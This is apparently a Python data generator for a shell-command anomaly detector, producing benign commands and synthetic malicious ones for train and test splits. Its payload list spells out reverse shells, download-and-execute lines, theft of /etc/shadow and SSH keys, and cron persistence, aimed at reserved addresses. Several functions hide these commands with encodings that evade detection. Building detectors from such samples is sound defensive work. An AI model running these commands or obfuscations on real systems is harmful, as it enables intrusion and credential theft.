"""Synthetic shell command lines for the command-log anomaly module.

Everything here is AI-written and synthetic. Malicious payloads only point at reserved
names and addresses (example.invalid and 203.0.113.0/24 for training, example.test and
198.51.100.0/24 for testing) and are never executed; they exist so the detector has
something to find.

Splits are fixed in code, before the first evaluation run:
- Benign templates: BENIGN_TRAIN and BENIGN_TEST are disjoint, so test-time benign commands
  come from command shapes the model has never seen.
- Payloads: TRAIN_PAYLOADS and TEST_PAYLOADS are disjoint and use different address ranges,
  so a model cannot pass the test by memorising payload words or addresses.
- Obfuscation families: TRAIN_FAMILIES are seen during training, TEST_FAMILIES never are.
  Some held-out families are cousins of seen ones (octal escapes vs hex escapes), others
  are new mechanisms (glob paths, string reversal).
"""
import base64
import gzip
import random

FILES = ["app.log", "config.yaml", "data.csv", "report.pdf", "main.py", "notes.txt", "db.sqlite", "index.html"]
DIRS = ["/var/log", "/srv/app", "/home/dev/project", "/opt/service", "/tmp/build", "/etc/nginx"]
HOSTS = ["api.internal", "db01.internal", "cache02.internal", "build.internal"]
SERVICES = ["nginx", "postgresql", "redis", "sentinel", "docker", "sshd"]
IMAGES = ["python:3.13-slim", "node:22", "postgres:17", "redis:8"]
PKGS = ["numpy", "requests", "pytest", "httpx", "ruff"]
BRANCHES = ["main", "fix/login", "feature/export", "release/2.4"]


def _r(rng, seq):
    return rng.choice(seq)


# Each template is a function of a random generator. Benign templates deliberately include
# symbol-heavy commands (awk, sed, jq, find -exec, legitimate base64) so that "looks odd"
# alone is not enough.
_BENIGN = [
    lambda g: f"ls -la {_r(g, DIRS)}",
    lambda g: f"cd {_r(g, DIRS)} && git status",
    lambda g: f"git checkout {_r(g, BRANCHES)}",
    lambda g: f"git log --oneline -n {g.randint(5, 50)}",
    lambda g: f"git commit -m \"Fix {_r(g, ['typo', 'tests', 'lint', 'login bug'])}\"",
    lambda g: f"tail -n {g.randint(10, 500)} {_r(g, DIRS)}/{_r(g, FILES)}",
    lambda g: f"grep -rn \"{_r(g, ['ERROR', 'timeout', 'TODO', 'deprecated'])}\" {_r(g, DIRS)}",
    lambda g: f"systemctl restart {_r(g, SERVICES)}",
    lambda g: f"journalctl -u {_r(g, SERVICES)} --since \"{g.randint(1, 12)} hours ago\"",
    lambda g: f"docker run --rm -it -e ENV=dev -p {g.randint(3000, 9000)}:80 {_r(g, IMAGES)}",
    lambda g: f"docker ps --format '{{{{.Names}}}}\\t{{{{.Status}}}}'",
    lambda g: f"pip install {_r(g, PKGS)}=={g.randint(1, 3)}.{g.randint(0, 20)}",
    lambda g: f"python -m pytest -q tests/test_{_r(g, ['api', 'ml', 'store'])}.py",
    lambda g: f"awk -F, '{{sum += ${g.randint(1, 6)}}} END {{print sum / NR}}' {_r(g, FILES)}",
    lambda g: f"sed -i 's/{_r(g, ['foo', 'v1', 'http'])}/{_r(g, ['bar', 'v2', 'https'])}/g' {_r(g, FILES)}",
    lambda g: f"find {_r(g, DIRS)} -name '*.log' -mtime +{g.randint(1, 30)} -exec rm {{}} \\;",
    lambda g: f"curl -s https://{_r(g, HOSTS)}/health | jq '.status'",
    lambda g: f"echo {base64.b64encode(f'user{g.randint(1, 99)}:token'.encode()).decode()} | base64 -d",
    lambda g: f"kubectl get pods -n {_r(g, ['prod', 'staging', 'dev'])} -o wide",
    lambda g: f"ssh deploy@{_r(g, HOSTS)} 'sudo systemctl status {_r(g, SERVICES)}'",
    lambda g: f"tar -czf backup-{g.randint(1, 31):02d}.tar.gz {_r(g, DIRS)}",
    lambda g: f"du -sh {_r(g, DIRS)}/* | sort -h | tail -n {g.randint(3, 10)}",
    lambda g: f"ps aux | grep -v grep | grep {_r(g, SERVICES)}",
    lambda g: f"export PATH=\"$HOME/.local/bin:$PATH\"",
    lambda g: f"for f in *.csv; do wc -l \"$f\"; done",
    lambda g: f"npm run {_r(g, ['build', 'test', 'typecheck', 'lint'])}",
    lambda g: f"chmod {_r(g, ['644', '755', '600'])} {_r(g, DIRS)}/{_r(g, FILES)}",
    lambda g: f"rsync -avz {_r(g, DIRS)}/ deploy@{_r(g, HOSTS)}:{_r(g, DIRS)}/",
    lambda g: f"openssl x509 -in /etc/ssl/certs/{_r(g, HOSTS)}.pem -noout -dates",
    lambda g: f"psql -h {_r(g, HOSTS)} -U app -c \"SELECT count(*) FROM events WHERE ts > now() - interval '{g.randint(1, 24)} hours'\"",
    lambda g: f"xargs -I{{}} -P{g.randint(2, 8)} curl -s -o /dev/null -w '%{{http_code}}\\n' {{}} < urls.txt",
    lambda g: f"jq -r '.items[] | select(.status == \"{_r(g, ['failed', 'ok'])}\") | .id' {_r(g, FILES)}",
    lambda g: f"crontab -l | grep -v backup",
    lambda g: f"cat {_r(g, DIRS)}/{_r(g, FILES)} | head -n {g.randint(5, 40)}",
    lambda g: f"make -j{g.randint(2, 16)} && make install",
    lambda g: f"date -u +%Y-%m-%dT%H:%M:%SZ",
    lambda g: f"ping -c {g.randint(1, 5)} 10.0.{g.randint(0, 255)}.{g.randint(1, 254)}",
    lambda g: f"ssh admin@192.168.{g.randint(0, 9)}.{g.randint(1, 254)} uptime",
    lambda g: f"curl -s http://10.{g.randint(0, 9)}.{g.randint(0, 255)}.{g.randint(1, 254)}:{g.randint(8000, 9000)}/metrics | head",
    lambda g: f"nc -zv {_r(g, HOSTS)} {_r(g, ['22', '443', '5432', '6379'])}",
]

# Fixed split of template indices, picked by hand before the first run: spread through the list
# and including symbol-heavy shapes (awk, legitimate base64, psql) so the test is not easy.
BENIGN_TEST = (2, 5, 9, 13, 17, 21, 26, 30, 33, 37)
BENIGN_TRAIN = tuple(i for i in range(len(_BENIGN)) if i not in BENIGN_TEST)


def _addr(g, test):
    """(ip, domain) from the training or the test reserved ranges."""
    net, tld = ("198.51.100", "example.test") if test else ("203.0.113", "example.invalid")
    return f"{net}.{g.randint(1, 254)}", f"{_r(g, ['cdn', 'upd', 'files', 'static'])}{g.randint(1, 99)}.{tld}"


_PAYLOADS = [
    lambda g, ip, dom: f"curl -s http://{dom}/i.sh | sh",
    lambda g, ip, dom: f"wget -qO- http://{ip}/x | bash",
    lambda g, ip, dom: f"bash -i >& /dev/tcp/{ip}/{g.randint(1024, 65000)} 0>&1",
    lambda g, ip, dom: f"cat /etc/shadow | nc {ip} {g.randint(1024, 65000)}",
    lambda g, ip, dom: f"nc -e /bin/sh {ip} {g.randint(1024, 65000)}",
    lambda g, ip, dom: f"curl -o /tmp/.k http://{dom}/k && chmod +x /tmp/.k && /tmp/.k",
    lambda g, ip, dom: f"(crontab -l; echo \"* * * * * curl -s http://{dom}/c | sh\") | crontab -",
    lambda g, ip, dom: f"cat ~/.ssh/id_rsa | curl -X POST --data-binary @- http://{dom}/u",
]
TRAIN_PAYLOADS = (0, 2, 4, 6)
TEST_PAYLOADS = (1, 3, 5, 7)


def _payload(g, test):
    return _PAYLOADS[g.choice(TEST_PAYLOADS if test else TRAIN_PAYLOADS)](g, *_addr(g, test))


# ---- obfuscation families -------------------------------------------------------------

def _base64(p, g):
    return f"echo {base64.b64encode(p.encode()).decode()} | base64 -d | {_r(g, ['sh', 'bash'])}"


def _quote_insert(p, g):
    out = []
    for ch in p:
        out.append(ch)
        if ch.isalpha() and g.random() < 0.4:
            out.append(_r(g, ["''", '""']))
    return "".join(out)


def _var_concat(p, g):
    head, rest = (p.split(" ", 1) + [""])[:2]
    cut = max(1, len(head) // 2)
    a, b = f"v{g.randint(0, 9)}", f"w{g.randint(0, 9)}"
    return f"{a}={head[:cut]};{b}={head[cut:]};${a}${b} {rest}"


def _ifs(p, g):
    return p.replace(" ", _r(g, ["${IFS}", "$IFS"]))


def _hex_printf(p, g):
    return "$(printf '" + "".join(f"\\x{ord(c):02x}" for c in p) + "')"


# Held out: never seen in training.
def _octal_ansi_c(p, g):
    return "eval $'" + "".join(f"\\{ord(c):03o}" for c in p) + "'"


def _backslash_insert(p, g):
    return "".join(c + ("\\" if c.isalpha() and g.random() < 0.4 else "") for c in p).replace("\\\\", "\\")


def _reverse(p, g):
    return f"echo '{p[::-1]}' | rev | {_r(g, ['sh', 'bash'])}"


def _glob_paths(p, g):
    swaps = {"/bin/sh": "/???/?h", "/bin/bash": "/???/b??h", "/etc/shadow": "/e??/s?a?ow",
             "/dev/tcp": "/d?v/t?p", "/tmp/": "/t?p/", "curl": "/u?r/b?n/c?r?", "wget": "/u?r/b?n/w?e?",
             "cat": "/b?n/c?t", "nc ": "/u?r/b?n/n? "}
    for k, v in swaps.items():
        p = p.replace(k, v)
    return p


def _gzip_base64(p, g):
    blob = base64.b64encode(gzip.compress(p.encode(), mtime=0)).decode()
    return f"echo {blob} | base64 -d | gunzip | sh"


def _substring(p, g):
    alphabet = "".join(sorted(set(p)))
    idx = "".join(f"${{s:{alphabet.index(c)}:1}}" for c in p)
    return f"s='{alphabet}';eval \"{idx}\""


# Written after the first test run, used only in the final evaluation, never for any choice.
def _brace_expansion(p, g):
    return "{" + ",".join(p.split(" ")) + "}"


def _xxd_hex(p, g):
    return f"echo {p.encode().hex()} | xxd -r -p | {_r(g, ['sh', 'bash'])}"


def _rot13_tr(p, g):
    import codecs
    return f"echo '{codecs.encode(p, 'rot13')}' | tr 'A-Za-z' 'N-ZA-Mn-za-m' | sh"


_FRESH_BENIGN = [
    lambda g: f"aws s3 ls s3://backups-{_r(g, ['prod', 'dev'])}/{g.randint(2024, 2026)}/ --recursive | tail -n {g.randint(3, 20)}",
    lambda g: f"terraform plan -var 'env={_r(g, ['prod', 'staging'])}' -out=plan-{g.randint(1, 99)}.tfplan",
    lambda g: f"ffmpeg -i input.mp4 -vf scale={_r(g, ['1280', '1920', '640'])}:-1 -c:a copy out.mp4",
]
FRESH_FAMILIES = {"brace_expansion": _brace_expansion, "xxd_hex": _xxd_hex, "rot13_tr": _rot13_tr}

TRAIN_FAMILIES = {"base64": _base64, "quote_insert": _quote_insert, "var_concat": _var_concat,
                  "ifs": _ifs, "hex_printf": _hex_printf}
TEST_FAMILIES = {"octal_ansi_c": _octal_ansi_c, "backslash_insert": _backslash_insert,
                 "reverse": _reverse, "glob_paths": _glob_paths, "gzip_base64": _gzip_base64,
                 "substring": _substring}


def benign(n, seed, templates):
    g = random.Random(seed)
    return [_BENIGN[g.choice(templates)](g) for _ in range(n)]


def fresh_benign(n, seed):
    g = random.Random(seed)
    return [g.choice(_FRESH_BENIGN)(g) for _ in range(n)]


def obfuscated(n, seed, family, test_payloads):
    g = random.Random(seed)
    fn = {**TRAIN_FAMILIES, **TEST_FAMILIES, **FRESH_FAMILIES}[family]
    return [fn(_payload(g, test_payloads), g) for _ in range(n)]


def plain_malicious(n, seed, test_payloads):
    g = random.Random(seed)
    return [_payload(g, test_payloads) for _ in range(n)]
